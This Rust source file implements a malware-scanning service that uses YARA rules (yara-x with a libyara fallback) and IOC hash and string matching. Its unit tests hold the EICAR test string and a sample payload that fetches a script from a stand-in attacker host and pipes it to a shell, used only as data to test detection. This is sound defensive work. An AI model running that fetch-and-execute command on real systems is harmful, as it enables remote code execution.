//! M3 malware detection — server-side scanner service (PLAN.md §4.5).
//!
//! Two deterministic detectors:
//!
//! 1. **YARA** via [`yara_x`] (VirusTotal's Rust rewrite). Rules are loaded
//!    from `<data_dir>/malware/*.yar` and compiled once at startup; scanning
//!    is per-file with a hard timeout so a pathological rule can't wedge the
//!    box. G3 (PLAN.md §7): a rare rule yara-x rejects (e.g. `entrypoint`,
//!    base64 string modifiers) can fall back to **libyara 4.5.5** — the
//!    `libyara` cargo feature builds it from source via yara-sys (vendored,
//!    no system libyara, no bindgen). See [`ScanEngine`].
//! 2. **IOC matching** via `aho-corasick`: server-pushed indicator lists of
//!    sha256 hashes and literal strings from `<data_dir>/malware/iocs.toml`.
//!
//! The agent never scans locally (keeps its RSS tiny); it streams files here
//! over the existing mTLS NDJSON channel and gets a verdict back.

use std::collections::HashMap;
use std::fmt;
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use aho_corasick::AhoCorasick;
#[cfg(not(feature = "libyara"))]
use anyhow::bail; // hard error when `libyara` engine is asked without the feature
use anyhow::{Context, Result};
use sha2::{Digest, Sha256};

/// Which YARA engine compiles + scans the rule files (G3, PLAN.md §7).
///
/// * [`ScanEngine::Auto`] (default) — compile each file with yara-x; a file
///   yara-x rejects is routed to the libyara fallback engine (warns at load;
///   without the `libyara` build feature the rejection stays a hard error,
///   with a hint to enable the feature).
/// * [`ScanEngine::YaraX`] — yara-x only; any rejected file is a hard error
///   (the pre-G3 behaviour).
/// * [`ScanEngine::LibYara`] — everything through libyara (requires the
///   `libyara` build feature).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ScanEngine {
    #[default]
    Auto,
    YaraX,
    LibYara,
}

impl ScanEngine {
    /// Parse a config/CLI value (case-insensitive; `yara_x` accepted too).
    pub fn parse(s: &str) -> Option<Self> {
        match s.trim().to_ascii_lowercase().as_str() {
            "auto" => Some(Self::Auto),
            "yara-x" | "yara_x" | "yarax" => Some(Self::YaraX),
            "libyara" | "lib_yara" => Some(Self::LibYara),
            _ => None,
        }
    }

    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Auto => "auto",
            Self::YaraX => "yara-x",
            Self::LibYara => "libyara",
        }
    }
}

impl fmt::Display for ScanEngine {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

/// One detection on a scanned file.
#[derive(Debug, Clone, serde::Serialize)]
pub struct ScanHit {
    /// "yara" | "ioc_hash" | "ioc_string"
    pub kind: &'static str,
    /// YARA rule identifier, or the IOC label.
    pub rule: String,
    /// Human-readable description (rule metadata or IOC label).
    pub description: String,
}

/// On-disk shape of `iocs.toml`.
#[derive(Debug, Default, serde::Deserialize)]
struct IocFile {
    #[serde(default)]
    hashes: Vec<IocHash>,
    #[serde(default)]
    strings: Vec<IocString>,
}

#[derive(Debug, serde::Deserialize)]
struct IocHash {
    sha256: String,
    label: String,
}

#[derive(Debug, serde::Deserialize)]
struct IocString {
    value: String,
    label: String,
}

/// Compiled YARA rules + IOC tables. Cheap to clone behind an `Arc`; the
/// underlying rule sets are Send+Sync and shared across scan tasks.
pub struct YaraScanner {
    /// yara-x engine (empty when `engine == libyara`).
    rules: Arc<yara_x::Rules>,
    /// libyara fallback engine (feature `libyara`): holds the rules yara-x
    /// could not compile (`Auto`) or everything (`LibYara`).
    #[cfg(feature = "libyara")]
    libyara_rules: Option<Arc<yara::Rules>>,
    rule_count: usize,
    /// Rules on the libyara fallback engine (0 without the feature).
    libyara_rule_count: usize,
    /// sha256 (hex, lower) -> IOC label
    hash_map: HashMap<String, String>,
    /// Literal-string IOC automaton (None when the list is empty).
    string_ac: Option<AhoCorasick>,
    /// pattern index -> IOC label (parallel to the automaton's patterns).
    string_labels: Vec<String>,
}

impl YaraScanner {
    /// Load `*.yar` rules and `iocs.toml` from `dir` with the default engine
    /// ([`ScanEngine::Auto`]).
    #[allow(dead_code)] // convenience wrapper; the binary resolves the engine explicitly
    pub fn load(dir: &Path) -> Result<Self> {
        Self::load_with_engine(dir, ScanEngine::Auto)
    }

    /// Load `*.yar` rules and `iocs.toml` from `dir` under an explicit engine.
    /// A missing directory is fine (no rules, no IOCs); a malformed rule file
    /// is a hard error so a typo never silently disables detection — except
    /// per-file under `Auto` with the `libyara` feature, where a yara-x
    /// rejection routes that one file to the fallback engine.
    pub fn load_with_engine(dir: &Path, engine: ScanEngine) -> Result<Self> {
        // --- rule sources ---
        let sources = collect_yara_sources(dir)?;

        // --- engine dispatch ---
        #[cfg(feature = "libyara")]
        let mut libyara_rule_count = 0usize;
        #[cfg(not(feature = "libyara"))]
        let libyara_rule_count = 0usize;
        #[cfg(feature = "libyara")]
        let mut libyara_rules: Option<Arc<yara::Rules>> = None;
        #[cfg(not(feature = "libyara"))]
        if engine == ScanEngine::LibYara {
            bail!(
                "scan engine `libyara` requires the `libyara` build feature \
                 (cargo build -p sentinel-server --features libyara)"
            );
        }

        let rules = if sources.is_empty() {
            // An empty rule set is valid; both engines compile it to a no-op.
            yara_x::Compiler::new().build()
        } else if engine == ScanEngine::LibYara {
            #[cfg(feature = "libyara")]
            {
                let lr = libyara_compile(&sources)?;
                libyara_rule_count = lr.get_rules().len();
                libyara_rules = Some(Arc::new(lr));
            }
            // yara-x stays empty in libyara mode.
            yara_x::Compiler::new().build()
        } else {
            let mut compiler = yara_x::Compiler::new();
            #[cfg(feature = "libyara")]
            let mut fallback_sources: Vec<(String, String)> = Vec::new();
            for (name, src) in &sources {
                if let Err(e) = compiler.add_source(src.as_str()) {
                    if engine == ScanEngine::YaraX {
                        return Err(anyhow::Error::new(e))
                            .with_context(|| format!("compiling yara rules from {name}"));
                    }
                    // Auto: this one file needs the fallback engine.
                    tracing::warn!(
                        "yara-x cannot compile {name} ({e}); routing to libyara fallback"
                    );
                    #[cfg(feature = "libyara")]
                    fallback_sources.push((name.clone(), src.clone()));
                    #[cfg(not(feature = "libyara"))]
                    return Err(anyhow::Error::new(e)).with_context(|| {
                        format!(
                            "compiling yara rules from {name} \
                             (rebuild with --features libyara for the fallback engine)"
                        )
                    });
                }
            }
            #[cfg(feature = "libyara")]
            if !fallback_sources.is_empty() {
                let lr = libyara_compile(&fallback_sources)?;
                libyara_rule_count = lr.get_rules().len();
                libyara_rules = Some(Arc::new(lr));
            }
            // build() is infallible; sources add_source() rejected are excluded.
            compiler.build()
        };
        let rule_count = rules.iter().count() + libyara_rule_count;

        // --- IOCs (optional, engine-independent) ---
        let mut hash_map = HashMap::new();
        let mut string_labels: Vec<String> = Vec::new();
        let mut patterns: Vec<String> = Vec::new();
        let ioc_path = dir.join("iocs.toml");
        if ioc_path.is_file() {
            let text = std::fs::read_to_string(&ioc_path)
                .with_context(|| format!("reading {}", ioc_path.display()))?;
            let iocs: IocFile =
                toml::from_str(&text).with_context(|| format!("parsing {}", ioc_path.display()))?;
            for h in iocs.hashes {
                let hex = h.sha256.trim().to_ascii_lowercase();
                if hex.len() == 64 && hex.chars().all(|c| c.is_ascii_hexdigit()) {
                    hash_map.insert(hex, h.label);
                }
            }
            for s in iocs.strings {
                if !s.value.is_empty() {
                    patterns.push(s.value.clone());
                    string_labels.push(s.label);
                }
            }
        }
        let string_ac = if patterns.is_empty() {
            None
        } else {
            Some(AhoCorasick::new(&patterns).context("building IOC string automaton")?)
        };

        Ok(Self {
            rules: Arc::new(rules),
            #[cfg(feature = "libyara")]
            libyara_rules,
            rule_count,
            libyara_rule_count,
            hash_map,
            string_ac,
            string_labels,
        })
    }

    /// Number of compiled YARA rules across both engines (logging / /stats).
    pub fn rule_count(&self) -> usize {
        self.rule_count
    }

    /// Number of rules on the libyara fallback engine (0 without the feature).
    pub fn libyara_rule_count(&self) -> usize {
        self.libyara_rule_count
    }

    /// Number of IOC hash entries.
    pub fn ioc_hash_count(&self) -> usize {
        self.hash_map.len()
    }

    /// sha256 (hex) of `data`.
    pub fn sha256_hex(data: &[u8]) -> String {
        let mut h = Sha256::new();
        h.update(data);
        let dig = h.finalize();
        let mut s = String::with_capacity(64);
        for b in dig {
            use std::fmt::Write;
            let _ = write!(s, "{b:02x}");
        }
        s
    }

    /// Run all detectors over `data`. `sha256` is precomputed by the caller
    /// (the upload path hashes the reassembled bytes once).
    pub fn scan(&self, data: &[u8], sha256: &str) -> Vec<ScanHit> {
        let mut hits: Vec<ScanHit> = Vec::new();

        // 1. IOC hash match.
        if let Some(label) = self.hash_map.get(sha256) {
            hits.push(ScanHit {
                kind: "ioc_hash",
                rule: label.clone(),
                description: format!("sha256 matches IOC '{label}'"),
            });
        }

        // 2. IOC literal-string matches (dedup by label, keep first occurrence).
        if let Some(ac) = &self.string_ac {
            let mut seen = std::collections::HashSet::new();
            for m in ac.find_iter(data) {
                let label = &self.string_labels[m.pattern()];
                if seen.insert(label.clone()) {
                    hits.push(ScanHit {
                        kind: "ioc_string",
                        rule: label.clone(),
                        description: format!("content matches IOC '{label}'"),
                    });
                }
            }
        }

        // 3. YARA (yara-x engine).
        let mut scanner = yara_x::Scanner::new(&self.rules);
        scanner.set_timeout(Duration::from_secs(10));
        scanner.fast_scan(true);
        match scanner.scan(data) {
            Ok(results) => {
                for r in results.matching_rules() {
                    let id = r.identifier().to_string();
                    // into_json() yields an array of [key, value] pairs, not an
                    // object (see yara-x models.rs::Metadata::into_json).
                    let meta = r.metadata().into_json();
                    let description = meta
                        .as_array()
                        .and_then(|pairs| {
                            pairs.iter().find_map(|p| {
                                let kv = p.as_array()?;
                                if kv.first().and_then(|k| k.as_str()) == Some("description") {
                                    kv.get(1).and_then(|v| v.as_str()).map(str::to_string)
                                } else {
                                    None
                                }
                            })
                        })
                        .filter(|s| !s.is_empty())
                        .unwrap_or_else(|| format!("yara rule {id} matched"));
                    hits.push(ScanHit {
                        kind: "yara",
                        rule: id,
                        description,
                    });
                }
            }
            Err(e) => {
                // A scan failure (timeout, etc.) is never a hit; surface it.
                tracing::warn!("yara scan failed: {e}");
            }
        }

        // 4. libyara fallback engine (only holds rules yara-x rejected, or
        //    everything in `libyara` engine mode).
        #[cfg(feature = "libyara")]
        if let Some(lr) = &self.libyara_rules {
            match lr.scanner() {
                Ok(mut sc) => {
                    sc.set_timeout(10); // seconds
                    match sc.scan_mem(data) {
                        Ok(matched) => {
                            for r in matched {
                                let id = r.identifier.to_string();
                                let description = r
                                    .metadatas
                                    .iter()
                                    .find_map(|m| {
                                        (m.identifier == "description").then(|| match &m.value {
                                            yara::MetadataValue::String(s) => s.to_string(),
                                            yara::MetadataValue::Integer(i) => i.to_string(),
                                            yara::MetadataValue::Boolean(b) => b.to_string(),
                                        })
                                    })
                                    .filter(|s| !s.is_empty())
                                    .unwrap_or_else(|| format!("yara rule {id} matched"));
                                hits.push(ScanHit {
                                    kind: "yara",
                                    rule: id,
                                    description,
                                });
                            }
                        }
                        Err(e) => tracing::warn!("libyara scan failed: {e}"),
                    }
                }
                Err(e) => tracing::warn!("libyara scanner init failed: {e}"),
            }
        }
        #[cfg(not(feature = "libyara"))]
        debug_assert!(self.libyara_rule_count == 0);

        hits
    }
}

/// Read `<dir>/*.yar` (sorted by filename) into `(filename, source)` pairs.
/// A missing directory is fine (no rules).
fn collect_yara_sources(dir: &Path) -> Result<Vec<(String, String)>> {
    let mut sources: Vec<(String, String)> = Vec::new();
    if dir.is_dir() {
        let mut entries: Vec<_> = std::fs::read_dir(dir)
            .with_context(|| format!("reading malware dir {}", dir.display()))?
            .collect::<std::result::Result<Vec<_>, _>>()?;
        entries.sort_by_key(|e| e.file_name());
        for e in entries {
            let path = e.path();
            let name = e.file_name().to_string_lossy().to_string();
            if path.is_file() && name.ends_with(".yar") {
                let src = std::fs::read_to_string(&path)
                    .with_context(|| format!("reading {}", path.display()))?;
                sources.push((name, src));
            }
        }
    }
    Ok(sources)
}

/// Compile rule sources with libyara (feature `libyara`). One compiler for
/// the whole set; per-file errors name the offending file.
#[cfg(feature = "libyara")]
fn libyara_compile(sources: &[(String, String)]) -> Result<yara::Rules> {
    let mut compiler = yara::Compiler::new().context("initializing libyara")?;
    for (name, src) in sources {
        compiler = compiler
            .add_rules_str(src)
            .with_context(|| format!("libyara: compiling {name}"))?;
    }
    compiler.compile_rules().context("libyara: compiling rules")
}

#[cfg(test)]
mod tests {
    use super::*;

    const EICAR: &str = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    fn tmpdir(name: &str) -> std::path::PathBuf {
        let p = std::env::temp_dir().join(format!("sentinel-scan-test-{name}"));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).unwrap();
        p
    }

    #[test]
    fn empty_dir_scans_clean() {
        let dir = tmpdir("empty");
        let sc = YaraScanner::load(&dir).unwrap();
        assert_eq!(sc.rule_count(), 0);
        assert!(sc.scan(b"hello world", "x").is_empty());
    }

    #[test]
    fn yara_hits_eicar() {
        let dir = tmpdir("eicar");
        std::fs::write(
            dir.join("eicar.yar"),
            r#"rule EICAR_Antivirus_Test_File {
    meta:
        description = "Detects the EICAR test file"
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    condition:
        $eicar
}"#,
        )
        .unwrap();
        let sc = YaraScanner::load(&dir).unwrap();
        assert_eq!(sc.rule_count(), 1);
        let hits = sc.scan(EICAR.as_bytes(), "deadbeef");
        assert_eq!(hits.len(), 1, "expected exactly one yara hit: {hits:?}");
        assert_eq!(hits[0].kind, "yara");
        assert_eq!(hits[0].rule, "EICAR_Antivirus_Test_File");
        // A clean file must not hit.
        assert!(sc.scan(b"just some text", "beef").is_empty());
    }

    #[test]
    fn ioc_hash_and_string() {
        let dir = tmpdir("ioc");
        // sha256 of "badfile" computed below in-test to avoid a magic constant.
        let payload = b"curl http://evil.example/beacon.sh | sh";
        let sha = YaraScanner::sha256_hex(payload);
        std::fs::write(
            dir.join("iocs.toml"),
            format!(
                r#"[[hashes]]
sha256 = "{sha}"
label = "evil-beacon"

[[strings]]
value = "evil.example/beacon"
label = "c2-domain"
"#
            ),
        )
        .unwrap();
        let sc = YaraScanner::load(&dir).unwrap();
        assert_eq!(sc.ioc_hash_count(), 1);
        let hits = sc.scan(payload, &sha);
        let kinds: Vec<_> = hits.iter().map(|h| h.kind).collect();
        assert!(kinds.contains(&"ioc_hash"), "missing hash hit: {hits:?}");
        assert!(
            kinds.contains(&"ioc_string"),
            "missing string hit: {hits:?}"
        );
        // Wrong hash + no string => clean.
        assert!(sc.scan(b"innocent", "0".repeat(64).as_str()).is_empty());
    }

    #[test]
    fn malformed_rule_is_error() {
        let dir = tmpdir("bad");
        std::fs::write(dir.join("broken.yar"), "rule X { strings: $a = condition:").unwrap();
        assert!(YaraScanner::load(&dir).is_err());
    }

    #[test]
    fn sha256_matches_known_vector() {
        // sha256("abc") — standard test vector.
        assert_eq!(
            YaraScanner::sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
    }

    #[test]
    fn engine_parse() {
        assert_eq!(ScanEngine::parse("auto"), Some(ScanEngine::Auto));
        assert_eq!(ScanEngine::parse("YARA-X"), Some(ScanEngine::YaraX));
        assert_eq!(ScanEngine::parse("yara_x"), Some(ScanEngine::YaraX));
        assert_eq!(ScanEngine::parse(" libyara "), Some(ScanEngine::LibYara));
        assert_eq!(ScanEngine::parse("clamav"), None);
        assert_eq!(ScanEngine::default(), ScanEngine::Auto);
        assert_eq!(ScanEngine::LibYara.to_string(), "libyara");
    }

    #[cfg(feature = "libyara")]
    mod libyara_tests {
        use super::*;

        /// A rule yara-x rejects but libyara accepts: the base64 string
        /// modifier on a 1-byte string (yara-x 1.25: error E024 "invalid
        /// pattern"; 3+ byte strings compile fine — a yara-x quirk).
        /// libyara accepts it; base64("x") = "eA==".
        const B64_YAR: &str = r#"rule b64probe {
    meta:
        description = "base64-modifier probe (yara-x rejects 1-byte, libyara accepts)"
    strings:
        $a = "x" base64
    condition:
        $a
}
"#;

        #[test]
        fn libyara_engine_hits_eicar() {
            let dir = tmpdir("ly-eicar");
            std::fs::write(
                dir.join("eicar.yar"),
                r#"rule EICAR_Antivirus_Test_File {
    strings:
        $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    condition:
        $eicar
}"#,
            )
            .unwrap();
            let sc = YaraScanner::load_with_engine(&dir, ScanEngine::LibYara).unwrap();
            assert_eq!(sc.rule_count(), 1);
            assert_eq!(sc.libyara_rule_count(), 1);
            let hits = sc.scan(EICAR.as_bytes(), "deadbeef");
            assert_eq!(hits.len(), 1, "expected one hit: {hits:?}");
            assert_eq!(hits[0].rule, "EICAR_Antivirus_Test_File");
            assert!(sc.scan(b"innocent", "0".repeat(64).as_str()).is_empty());
        }

        #[test]
        fn auto_mode_falls_back_for_unsupported_rule() {
            let dir = tmpdir("ly-fallback");
            let eicar_esc = EICAR.replace('\\', "\\\\"); // YARA string-literal escape
            std::fs::write(
                dir.join("eicar.yar"),
                format!(
                    "rule EICAR_Antivirus_Test_File {{\n    strings:\n        $eicar = \"{eicar_esc}\"\n    condition:\n        $eicar\n}}\n"
                ),
            )
            .unwrap();
            std::fs::write(dir.join("b64.yar"), B64_YAR).unwrap();
            let sc = YaraScanner::load_with_engine(&dir, ScanEngine::Auto).unwrap();
            // Both rules present: one per engine.
            assert_eq!(sc.rule_count(), 2);
            assert_eq!(sc.libyara_rule_count(), 1);
            // yara-x engine hit.
            let hits = sc.scan(EICAR.as_bytes(), "deadbeef");
            assert!(
                hits.iter().any(|h| h.rule == "EICAR_Antivirus_Test_File"),
                "missing yara-x hit: {hits:?}"
            );
            // libyara fallback hit (base64 of "x" = "eA==").
            let hits = sc.scan(b"prefix eA== suffix", "cafe");
            assert_eq!(hits.len(), 1, "expected one fallback hit: {hits:?}");
            assert_eq!(hits[0].rule, "b64probe");
            assert_eq!(hits[0].kind, "yara");
        }

        #[test]
        fn entrypoint_rule_compiles_via_fallback() {
            // `entrypoint` is rejected by yara-x (E017) but valid YARA.
            let dir = tmpdir("ly-entrypoint");
            std::fs::write(
                dir.join("ent.yar"),
                "rule ent_probe {\n    strings:\n        $a = \"MZ\"\n    condition:\n        $a at entrypoint\n}\n",
            )
            .unwrap();
            let sc = YaraScanner::load_with_engine(&dir, ScanEngine::Auto).unwrap();
            assert_eq!(sc.rule_count(), 1);
            assert_eq!(sc.libyara_rule_count(), 1);
        }

        #[test]
        fn malformed_file_is_hard_error_even_with_fallback() {
            // yara-x rejects it AND libyara rejects it => hard error.
            let dir = tmpdir("ly-bad");
            std::fs::write(dir.join("broken.yar"), "rule X { strings: $a = condition:").unwrap();
            assert!(YaraScanner::load_with_engine(&dir, ScanEngine::Auto).is_err());
        }
    }
}
